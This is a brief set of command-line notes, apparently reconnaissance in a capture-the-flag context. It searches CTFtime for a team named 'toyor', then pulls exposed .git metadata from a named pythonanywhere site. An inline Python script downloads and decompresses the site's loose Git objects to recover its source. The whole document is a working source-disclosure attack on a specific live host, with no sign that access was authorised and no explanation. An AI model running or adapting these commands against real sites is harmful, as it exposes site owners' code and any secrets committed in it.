# CTFtime team autocomplete
curl -s -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Accept: application/json' \
  'https://ctftime.org/team/list/?q=toyor'

# Exposed Git metadata
curl -s https://toyoraljannah.pythonanywhere.com/.git/logs/HEAD
curl -s https://toyoraljannah.pythonanywhere.com/.git/refs/heads/master

# Fetch and decompress a loose Git object
python3 - <<'PY'
import urllib.request, zlib
sha = "PUT_OBJECT_SHA_HERE"
url = f"https://toyoraljannah.pythonanywhere.com/.git/objects/{sha[:2]}/{sha[2:]}"
data = zlib.decompress(urllib.request.urlopen(url).read())
print(data.split(b"\x00", 1)[1].decode(errors="replace"))
PY
